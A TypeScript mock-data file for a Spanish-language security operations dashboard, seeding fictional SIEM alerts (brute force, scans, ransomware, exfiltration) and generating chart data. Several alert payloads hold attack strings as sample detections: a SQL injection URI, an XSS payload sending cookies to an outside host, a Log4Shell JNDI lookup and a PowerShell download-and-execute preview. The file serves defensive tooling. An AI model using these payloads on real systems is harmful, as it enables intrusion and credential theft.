export type Severity = "critical" | "high" | "medium" | "low"
export type AlertStatus = "open" | "investigating" | "mitigated"
export type TimeRange = "24h" | "7d" | "30d"

export interface TimelineEntry {
  timestamp: number
  label: string
  actor: string
}

export interface GeoLocation {
  country: string
  countryCode: string
  city: string
  asn: string
}

export interface Alert {
  id: string
  severity: Severity
  status: AlertStatus
  rule: string
  ruleId: string
  description: string
  vector: string
  mitre: { id: string; name: string }
  sourceIp: string
  sourcePort: number
  destinationIp: string
  destinationPort: number
  protocol: "TCP" | "UDP" | "ICMP" | "HTTPS" | "DNS" | "SMB"
  host: string
  user?: string
  sensor: string
  timestamp: number
  eventCount: number
  location: GeoLocation
  hash: string
  payload: Record<string, unknown>
  timeline: TimelineEntry[]
}

/** Fixed reference "now" so server and client render identical mock data. */
export const REFERENCE_NOW = Date.UTC(2026, 11, 29, 14, 30, 0)

const MINUTE = 60_000
const HOUR = 60 * MINUTE
const DAY = 24 * HOUR

export const RANGE_MS: Record<TimeRange, number> = {
  "24h": DAY,
  "7d": 7 * DAY,
  "30d": 30 * DAY,
}

export const RANGE_LABEL: Record<TimeRange, string> = {
  "24h": "Últimas 24h",
  "7d": "7 días",
  "30d": "30 días",
}

export const SEVERITY_META: Record<Severity, { label: string; order: number }> = {
  critical: { label: "Crítico", order: 0 },
  high: { label: "Alto", order: 1 },
  medium: { label: "Medio", order: 2 },
  low: { label: "Bajo", order: 3 },
}

export const STATUS_META: Record<AlertStatus, { label: string }> = {
  open: { label: "Abierta" },
  investigating: { label: "En investigación" },
  mitigated: { label: "Mitigada" },
}

function hashString(input: string) {
  let h = 2166136261
  for (let i = 0; i < input.length; i++) {
    h ^= input.charCodeAt(i)
    h = Math.imul(h, 16777619)
  }
  return h >>> 0
}

export function mulberry32(seed: number) {
  let a = seed
  return () => {
    a |= 0
    a = (a + 0x6d2b79f5) | 0
    let t = Math.imul(a ^ (a >>> 15), 1 | a)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296
  }
}

function fakeSha256(seed: string) {
  const rand = mulberry32(hashString(seed))
  let out = ""
  for (let i = 0; i < 64; i++) out += Math.floor(rand() * 16).toString(16)
  return out
}

type AlertSeed = Omit<Alert, "timestamp" | "hash" | "timeline" | "id"> & {
  id: string
  minutesAgo: number
}

function buildTimeline(seed: AlertSeed, timestamp: number): TimelineEntry[] {
  const entries: TimelineEntry[] = [
    {
      timestamp: timestamp - 4 * MINUTE,
      label: `Primer evento capturado por ${seed.sensor}`,
      actor: "sensor",
    },
    {
      timestamp,
      label: `Regla ${seed.ruleId} disparada (${seed.eventCount.toLocaleString("es-ES")} eventos correlacionados)`,
      actor: "SIEM",
    },
    {
      timestamp: timestamp + 1 * MINUTE,
      label: `Enriquecimiento GeoIP y reputación de ${seed.sourceIp}`,
      actor: "SOAR",
    },
  ]
  if (seed.status === "investigating" || seed.status === "mitigated") {
    entries.push({
      timestamp: timestamp + 7 * MINUTE,
      label: "Alerta asignada a analista L1 para triaje",
      actor: "a.morales",
    })
  }
  if (seed.status === "mitigated") {
    entries.push({
      timestamp: timestamp + 26 * MINUTE,
      label: "Contención aplicada y alerta mitigada",
      actor: "a.morales",
    })
  }
  return entries
}

const seeds: AlertSeed[] = [
  {
    id: "EVT-7F3A21",
    minutesAgo: 12,
    severity: "critical",
    status: "open",
    rule: "Fuerza bruta SSH",
    ruleId: "SSH-BF-001",
    description: "1.842 intentos de autenticación fallidos contra root en 5 minutos",
    vector: "Credential Access · Password Guessing",
    mitre: { id: "T1110.001", name: "Brute Force: Password Guessing" },
    sourceIp: "185.220.101.47",
    sourcePort: 51422,
    destinationIp: "10.20.0.4",
    destinationPort: 22,
    protocol: "TCP",
    host: "srv-bastion-01",
    user: "root",
    sensor: "Suricata IDS (edge-fra)",
    eventCount: 1842,
    location: { country: "Alemania", countryCode: "DE", city: "Frankfurt", asn: "AS208294 · Tor exit node" },
    payload: {
      event_type: "auth_failure",
      service: "sshd",
      target_user: "root",
      attempts: 1842,
      window_sec: 300,
      client_version: "SSH-2.0-libssh_0.9.6",
      wordlist_match: "rockyou-top10k",
    },
  },
  {
    id: "EVT-7F3A1C",
    minutesAgo: 34,
    severity: "high",
    status: "investigating",
    rule: "Escaneo de puertos TCP SYN",
    ruleId: "NET-SCAN-014",
    description: "Barrido SYN sobre 1.024 puertos del rango DMZ",
    vector: "Discovery · Network Service Scanning",
    mitre: { id: "T1046", name: "Network Service Discovery" },
    sourceIp: "45.155.205.233",
    sourcePort: 40112,
    destinationIp: "203.0.113.10",
    destinationPort: 0,
    protocol: "TCP",
    host: "fw-edge-02",
    sensor: "Palo Alto PA-3220",
    eventCount: 1024,
    location: { country: "Rusia", countryCode: "RU", city: "Moscú", asn: "AS49505 · Selectel" },
    payload: {
      scan_type: "SYN",
      ports_probed: "1-1024",
      unique_ports: 1024,
      duration_sec: 41,
      tool_fingerprint: "masscan/1.3",
      flags: ["SYN"],
    },
  },
  {
    id: "EVT-7F3A0E",
    minutesAgo: 48,
    severity: "critical",
    status: "open",
    rule: "Intento de inyección SQL",
    ruleId: "WAF-SQLI-102",
    description: "Payload UNION SELECT en parámetro order_id de /api/v2/orders",
    vector: "Initial Access · Exploit Public-Facing Application",
    mitre: { id: "T1190", name: "Exploit Public-Facing Application" },
    sourceIp: "103.75.190.12",
    sourcePort: 61210,
    destinationIp: "10.20.10.13",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "web-prod-03",
    sensor: "Cloudflare WAF",
    eventCount: 37,
    location: { country: "Vietnam", countryCode: "VN", city: "Hanói", asn: "AS135905 · VNPT" },
    payload: {
      method: "GET",
      uri: "/api/v2/orders?order_id=1' UNION SELECT username,password FROM users--",
      user_agent: "sqlmap/1.8.2#stable",
      waf_action: "log",
      response_code: 500,
      matched_rule: "942100",
    },
  },
  {
    id: "EVT-7F39F8",
    minutesAgo: 72,
    severity: "critical",
    status: "investigating",
    rule: "Tráfico anómalo saliente",
    ruleId: "NDR-EXFIL-007",
    description: "4,7 GB transferidos a destino sin reputación en 18 minutos",
    vector: "Exfiltration · Exfiltration Over C2 Channel",
    mitre: { id: "T1041", name: "Exfiltration Over C2 Channel" },
    sourceIp: "10.20.4.17",
    sourcePort: 49833,
    destinationIp: "91.243.44.130",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "db-finance-01",
    sensor: "Zeek NDR (core-sw)",
    eventCount: 1,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 40 · Finanzas", asn: "RFC1918" },
    payload: {
      bytes_out: 5046586572,
      bytes_in: 18233,
      duration_sec: 1080,
      destination: "91.243.44.130",
      destination_reputation: "unknown",
      ja3: "e7d705a3286e19ea42f587b344ee6865",
      baseline_deviation: "+3.840%",
    },
  },
  {
    id: "EVT-7F39E2",
    minutesAgo: 100,
    severity: "high",
    status: "open",
    rule: "Login sospechoso · viaje imposible",
    ruleId: "IDP-UEBA-021",
    description: "Sesión de m.garcia desde Madrid y Singapur con 14 minutos de diferencia",
    vector: "Initial Access · Valid Accounts",
    mitre: { id: "T1078", name: "Valid Accounts" },
    sourceIp: "159.89.192.8",
    sourcePort: 55012,
    destinationIp: "sso.corp.local",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "sso-okta",
    user: "m.garcia",
    sensor: "Okta Identity Threat",
    eventCount: 2,
    location: { country: "Singapur", countryCode: "SG", city: "Singapur", asn: "AS14061 · DigitalOcean" },
    payload: {
      user: "m.garcia@corp.example",
      previous_login: { ip: "88.27.14.201", city: "Madrid", delta_min: 14 },
      mfa_method: "push",
      mfa_result: "approved",
      device: "Unknown · Chrome 131 / Linux",
      risk_score: 87,
    },
  },
  {
    id: "EVT-7F39D7",
    minutesAgo: 135,
    severity: "medium",
    status: "mitigated",
    rule: "Enumeración de directorios",
    ruleId: "WEB-ENUM-033",
    description: "2.310 respuestas 404 consecutivas desde un mismo origen",
    vector: "Reconnaissance · Active Scanning",
    mitre: { id: "T1595.003", name: "Wordlist Scanning" },
    sourceIp: "64.62.197.88",
    sourcePort: 38220,
    destinationIp: "10.20.10.11",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "web-prod-01",
    sensor: "Nginx access log",
    eventCount: 2310,
    location: { country: "Estados Unidos", countryCode: "US", city: "Fremont", asn: "AS6939 · Hurricane Electric" },
    payload: {
      status_404: 2310,
      sample_paths: ["/.env", "/wp-admin/", "/.git/config", "/backup.zip"],
      user_agent: "gobuster/3.6",
      rate_rps: 48,
    },
  },
  {
    id: "EVT-7F39C1",
    minutesAgo: 170,
    severity: "high",
    status: "open",
    rule: "PowerShell codificado (Base64)",
    ruleId: "EDR-PS-045",
    description: "powershell.exe -enc lanzado por winword.exe",
    vector: "Execution · Command and Scripting Interpreter",
    mitre: { id: "T1059.001", name: "PowerShell" },
    sourceIp: "10.20.8.52",
    sourcePort: 0,
    destinationIp: "10.20.8.52",
    destinationPort: 0,
    protocol: "TCP",
    host: "ws-fin-022",
    user: "l.ortega",
    sensor: "CrowdStrike Falcon",
    eventCount: 1,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 80 · Estaciones", asn: "RFC1918" },
    payload: {
      parent_process: "WINWORD.EXE",
      process: "powershell.exe",
      command_line: "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA...",
      decoded_preview: "IEX (New-Object Net.WebClient).DownloadString('http://...')",
      integrity_level: "medium",
    },
  },
  {
    id: "EVT-7F39B0",
    minutesAgo: 205,
    severity: "low",
    status: "open",
    rule: "Certificado TLS próximo a expirar",
    ruleId: "CFG-TLS-002",
    description: "El certificado de api.corp.example expira en 7 días",
    vector: "Higiene · Gestión de certificados",
    mitre: { id: "N/A", name: "Configuración" },
    sourceIp: "10.20.1.5",
    sourcePort: 0,
    destinationIp: "10.20.1.5",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "lb-public-01",
    sensor: "Escáner de configuración",
    eventCount: 1,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 10 · DMZ", asn: "RFC1918" },
    payload: {
      common_name: "api.corp.example",
      issuer: "R11 Let's Encrypt",
      not_after: "2027-01-05T00:00:00Z",
      days_left: 7,
    },
  },
  {
    id: "EVT-7F39A4",
    minutesAgo: 240,
    severity: "medium",
    status: "investigating",
    rule: "Consulta DNS a dominio DGA",
    ruleId: "DNS-DGA-011",
    description: "Resolución de xk2q9v7lp.top con entropía alta (4,2)",
    vector: "Command and Control · Dynamic Resolution",
    mitre: { id: "T1568.002", name: "Domain Generation Algorithms" },
    sourceIp: "10.20.6.33",
    sourcePort: 53122,
    destinationIp: "10.20.0.53",
    destinationPort: 53,
    protocol: "DNS",
    host: "ws-mkt-014",
    sensor: "Infoblox DNS Firewall",
    eventCount: 64,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 60 · Marketing", asn: "RFC1918" },
    payload: {
      query: "xk2q9v7lp.top",
      qtype: "A",
      entropy: 4.2,
      nxdomain_ratio: 0.91,
      family_guess: "Qakbot",
    },
  },
  {
    id: "EVT-7F3992",
    minutesAgo: 320,
    severity: "critical",
    status: "mitigated",
    rule: "Cifrado masivo de archivos",
    ruleId: "EDR-RANSOM-001",
    description: "3.120 archivos renombrados a .lockbit en 90 segundos",
    vector: "Impact · Data Encrypted for Impact",
    mitre: { id: "T1486", name: "Data Encrypted for Impact" },
    sourceIp: "10.20.3.91",
    sourcePort: 445,
    destinationIp: "10.20.3.20",
    destinationPort: 445,
    protocol: "SMB",
    host: "fs-share-02",
    user: "svc_backup",
    sensor: "CrowdStrike Falcon",
    eventCount: 3120,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 30 · Servidores", asn: "RFC1918" },
    payload: {
      files_modified: 3120,
      extension: ".lockbit",
      ransom_note: "Restore-My-Files.txt",
      process: "C:\\Users\\Public\\svch0st.exe",
      action_taken: "host_isolated",
    },
  },
  {
    id: "EVT-7F3987",
    minutesAgo: 360,
    severity: "medium",
    status: "mitigated",
    rule: "Fuerza bruta RDP",
    ruleId: "RDP-BF-004",
    description: "312 intentos fallidos contra Administrator",
    vector: "Credential Access · Brute Force",
    mitre: { id: "T1110", name: "Brute Force" },
    sourceIp: "194.26.29.113",
    sourcePort: 60231,
    destinationIp: "10.20.0.9",
    destinationPort: 3389,
    protocol: "TCP",
    host: "jump-win-01",
    user: "Administrator",
    sensor: "Windows Event 4625",
    eventCount: 312,
    location: { country: "Países Bajos", countryCode: "NL", city: "Ámsterdam", asn: "AS57523 · Chang Way" },
    payload: {
      event_id: 4625,
      logon_type: 10,
      target_user: "Administrator",
      attempts: 312,
      lockout_triggered: true,
    },
  },
  {
    id: "EVT-7F3975",
    minutesAgo: 450,
    severity: "low",
    status: "mitigated",
    rule: "Ping sweep ICMP",
    ruleId: "NET-SCAN-002",
    description: "Barrido ICMP echo sobre 254 hosts del segmento público",
    vector: "Discovery · Remote System Discovery",
    mitre: { id: "T1018", name: "Remote System Discovery" },
    sourceIp: "80.82.77.139",
    sourcePort: 0,
    destinationIp: "203.0.113.0/24",
    destinationPort: 0,
    protocol: "ICMP",
    host: "fw-edge-01",
    sensor: "Palo Alto PA-3220",
    eventCount: 254,
    location: { country: "Países Bajos", countryCode: "NL", city: "Ámsterdam", asn: "AS202425 · IP Volume" },
    payload: { icmp_type: 8, hosts_probed: 254, replies: 6, duration_sec: 12 },
  },
  {
    id: "EVT-7F3961",
    minutesAgo: 540,
    severity: "high",
    status: "open",
    rule: "XSS reflejado",
    ruleId: "WAF-XSS-210",
    description: "Script inyectado en parámetro ?q= de /search",
    vector: "Initial Access · Exploit Public-Facing Application",
    mitre: { id: "T1189", name: "Drive-by Compromise" },
    sourceIp: "41.216.188.50",
    sourcePort: 50918,
    destinationIp: "10.20.10.12",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "web-prod-02",
    sensor: "Cloudflare WAF",
    eventCount: 12,
    location: { country: "Nigeria", countryCode: "NG", city: "Lagos", asn: "AS37148 · Globacom" },
    payload: {
      method: "GET",
      uri: "/search?q=<script>fetch('//x.ng/c?'+document.cookie)</script>",
      waf_action: "challenge",
      matched_rule: "941100",
    },
  },
  {
    id: "EVT-7F394C",
    minutesAgo: 660,
    severity: "medium",
    status: "investigating",
    rule: "Acceso a bucket S3 desde IP no habitual",
    ruleId: "CLOUD-S3-018",
    description: "ListObjects y GetObject masivo en s3://corp-backups",
    vector: "Collection · Data from Cloud Storage",
    mitre: { id: "T1530", name: "Data from Cloud Storage" },
    sourceIp: "52.14.88.201",
    sourcePort: 443,
    destinationIp: "s3.eu-west-1.amazonaws.com",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "aws-s3-backups",
    user: "iam:ci-deployer",
    sensor: "AWS GuardDuty",
    eventCount: 1480,
    location: { country: "Estados Unidos", countryCode: "US", city: "Columbus, Ohio", asn: "AS16509 · Amazon" },
    payload: {
      finding: "Exfiltration:S3/AnomalousBehavior",
      principal: "arn:aws:iam::123456789012:user/ci-deployer",
      api_calls: { ListObjects: 92, GetObject: 1388 },
      bucket: "corp-backups",
    },
  },
  {
    id: "EVT-7F3938",
    minutesAgo: 840,
    severity: "low",
    status: "open",
    rule: "Contraseña de servicio sin rotar",
    ruleId: "IAM-HYG-009",
    description: "svc_sql no ha rotado su contraseña en 214 días",
    vector: "Higiene · Gestión de credenciales",
    mitre: { id: "T1078.002", name: "Domain Accounts" },
    sourceIp: "10.20.1.12",
    sourcePort: 0,
    destinationIp: "10.20.1.12",
    destinationPort: 389,
    protocol: "TCP",
    host: "ad-dc-01",
    user: "svc_sql",
    sensor: "Auditoría AD",
    eventCount: 1,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 10 · Core", asn: "RFC1918" },
    payload: { account: "svc_sql", pwd_last_set_days: 214, privileged: true, spn_registered: true },
  },
  {
    id: "EVT-7F3925",
    minutesAgo: 1080,
    severity: "high",
    status: "investigating",
    rule: "Exfiltración vía DNS tunneling",
    ruleId: "DNS-TUN-003",
    description: "Subdominios TXT de 220+ caracteres hacia c2.data-sync.io",
    vector: "Exfiltration · Exfiltration Over Alternative Protocol",
    mitre: { id: "T1048.003", name: "Exfiltration Over Unencrypted Protocol" },
    sourceIp: "10.20.5.77",
    sourcePort: 58003,
    destinationIp: "10.20.0.53",
    destinationPort: 53,
    protocol: "DNS",
    host: "ws-dev-031",
    sensor: "Zeek NDR (core-sw)",
    eventCount: 4210,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 50 · Desarrollo", asn: "RFC1918" },
    payload: {
      qtype: "TXT",
      domain: "c2.data-sync.io",
      avg_label_len: 224,
      queries_per_min: 310,
      tool_guess: "iodine",
    },
  },
  {
    id: "EVT-7F3913",
    minutesAgo: 1260,
    severity: "critical",
    status: "open",
    rule: "Explotación Log4Shell",
    ruleId: "IDS-CVE-44228",
    description: "Cadena JNDI en cabecera User-Agent (CVE-2021-44228)",
    vector: "Initial Access · Exploit Public-Facing Application",
    mitre: { id: "T1190", name: "Exploit Public-Facing Application" },
    sourceIp: "218.92.0.112",
    sourcePort: 44021,
    destinationIp: "10.20.12.8",
    destinationPort: 8080,
    protocol: "TCP",
    host: "app-legacy-01",
    sensor: "Suricata IDS (edge-fra)",
    eventCount: 9,
    location: { country: "China", countryCode: "CN", city: "Jiangsu", asn: "AS4134 · Chinanet" },
    payload: {
      header: "User-Agent",
      value: "${jndi:ldap://218.92.0.112:1389/Exploit}",
      cve: "CVE-2021-44228",
      outbound_ldap_seen: false,
    },
  },
  {
    id: "EVT-7F3888",
    minutesAgo: 2 * 24 * 60 + 190,
    severity: "medium",
    status: "mitigated",
    rule: "Password spraying en VPN",
    ruleId: "VPN-SPRAY-006",
    description: "1 contraseña probada contra 860 cuentas distintas",
    vector: "Credential Access · Password Spraying",
    mitre: { id: "T1110.003", name: "Password Spraying" },
    sourceIp: "179.43.128.10",
    sourcePort: 50211,
    destinationIp: "10.20.0.2",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "vpn-gw-01",
    sensor: "FortiGate SSL-VPN",
    eventCount: 860,
    location: { country: "Suiza", countryCode: "CH", city: "Zúrich", asn: "AS51852 · Private Layer" },
    payload: { unique_users: 860, password_hash_prefix: "5f4dcc", successes: 0 },
  },
  {
    id: "EVT-7F37D1",
    minutesAgo: 4 * 24 * 60 + 35,
    severity: "low",
    status: "mitigated",
    rule: "Escaneo de vulnerabilidades",
    ruleId: "WEB-VULN-001",
    description: "User-Agent Nessus contra entorno de staging",
    vector: "Reconnaissance · Vulnerability Scanning",
    mitre: { id: "T1595.002", name: "Vulnerability Scanning" },
    sourceIp: "167.94.138.44",
    sourcePort: 41888,
    destinationIp: "10.20.11.4",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "web-staging-01",
    sensor: "Nginx access log",
    eventCount: 5320,
    location: { country: "Estados Unidos", countryCode: "US", city: "Ann Arbor", asn: "AS398324 · Censys" },
    payload: { user_agent: "Nessus SOAP", requests: 5320, plugins_detected: 112 },
  },
  {
    id: "EVT-7F3502",
    minutesAgo: 12 * 24 * 60 + 400,
    severity: "high",
    status: "mitigated",
    rule: "Webshell detectada",
    ruleId: "FIM-WEBSHELL-002",
    description: "Archivo PHP ofuscado creado en /var/www/uploads/img.php",
    vector: "Persistence · Server Software Component",
    mitre: { id: "T1505.003", name: "Web Shell" },
    sourceIp: "5.188.86.172",
    sourcePort: 52771,
    destinationIp: "10.20.10.11",
    destinationPort: 443,
    protocol: "HTTPS",
    host: "web-prod-01",
    sensor: "Wazuh FIM",
    eventCount: 1,
    location: { country: "Rusia", countryCode: "RU", city: "San Petersburgo", asn: "AS49453 · Global Layer" },
    payload: { path: "/var/www/uploads/img.php", size_bytes: 4812, signature: "eval(base64_decode(", yara: "php_webshell_generic" },
  },
  {
    id: "EVT-7F3011",
    minutesAgo: 20 * 24 * 60 + 90,
    severity: "medium",
    status: "mitigated",
    rule: "Movimiento lateral SMB",
    ruleId: "EDR-LAT-012",
    description: "PsExec ejecutado contra 4 estaciones en 3 minutos",
    vector: "Lateral Movement · SMB/Windows Admin Shares",
    mitre: { id: "T1021.002", name: "SMB/Windows Admin Shares" },
    sourceIp: "10.20.2.40",
    sourcePort: 49712,
    destinationIp: "10.20.2.0/24",
    destinationPort: 445,
    protocol: "SMB",
    host: "ws-hr-007",
    user: "admin.temp",
    sensor: "CrowdStrike Falcon",
    eventCount: 4,
    location: { country: "Red interna", countryCode: "LAN", city: "VLAN 20 · RR. HH.", asn: "RFC1918" },
    payload: { tool: "PsExec64.exe", targets: ["ws-hr-002", "ws-hr-005", "ws-hr-009", "ws-hr-011"], share: "ADMIN$" },
  },
]

export const initialAlerts: Alert[] = seeds.map(({ minutesAgo, ...seed }) => {
  const timestamp = REFERENCE_NOW - minutesAgo * MINUTE
  return {
    ...seed,
    timestamp,
    hash: fakeSha256(seed.id),
    timeline: buildTimeline({ minutesAgo, ...seed }, timestamp),
  }
})

export interface ActivityPoint {
  label: string
  critical: number
  high: number
  medium: number
  low: number
}

const BUCKETS: Record<TimeRange, { count: number; size: number }> = {
  "24h": { count: 24, size: HOUR },
  "7d": { count: 28, size: 6 * HOUR },
  "30d": { count: 30, size: DAY },
}

function bucketLabel(range: TimeRange, ts: number) {
  const d = new Date(ts)
  const hh = String(d.getUTCHours()).padStart(2, "0")
  const dd = String(d.getUTCDate()).padStart(2, "0")
  const mm = String(d.getUTCMonth() + 1).padStart(2, "0")
  if (range === "24h") return `${hh}:00`
  if (range === "7d") return `${dd}/${mm} ${hh}h`
  return `${dd}/${mm}`
}

export function generateActivity(range: TimeRange, seed = 0): ActivityPoint[] {
  const { count, size } = BUCKETS[range]
  const rand = mulberry32(hashString(range) + seed * 7919)
  const scale = size / HOUR
  const points: ActivityPoint[] = []

  for (let i = count - 1; i >= 0; i--) {
    const ts = REFERENCE_NOW - i * size
    const hour = new Date(ts).getUTCHours()
    const workday = range === "30d" ? 1 : 0.55 + 0.45 * Math.sin(((hour - 6) / 24) * Math.PI * 2)
    const spike = rand() > 0.88 ? 2.4 : 1
    const noise = () => 0.75 + rand() * 0.5

    points.push({
      label: bucketLabel(range, ts),
      critical: Math.round(1.2 * scale * workday * noise() * spike),
      high: Math.round(4 * scale * workday * noise() * spike),
      medium: Math.round(9 * scale * workday * noise()),
      low: Math.round(14 * scale * (0.6 + workday * 0.4) * noise()),
    })
  }
  return points
}

export function sumActivity(points: ActivityPoint[]) {
  return points.reduce((acc, p) => acc + p.critical + p.high + p.medium + p.low, 0)
}

export const MTTR_MINUTES: Record<TimeRange, { current: number; previous: number }> = {
  "24h": { current: 18, previous: 23 },
  "7d": { current: 26, previous: 24 },
  "30d": { current: 31, previous: 38 },
}

export const BASE_BLOCKED_IPS = { current: 142, previous: 128 }

export const PREVIOUS_CRITICAL_OPEN = 3

export function isInternalIp(ip: string) {
  return /^10\.|^192\.168\.|^172\.(1[6-9]|2\d|3[01])\./.test(ip)
}
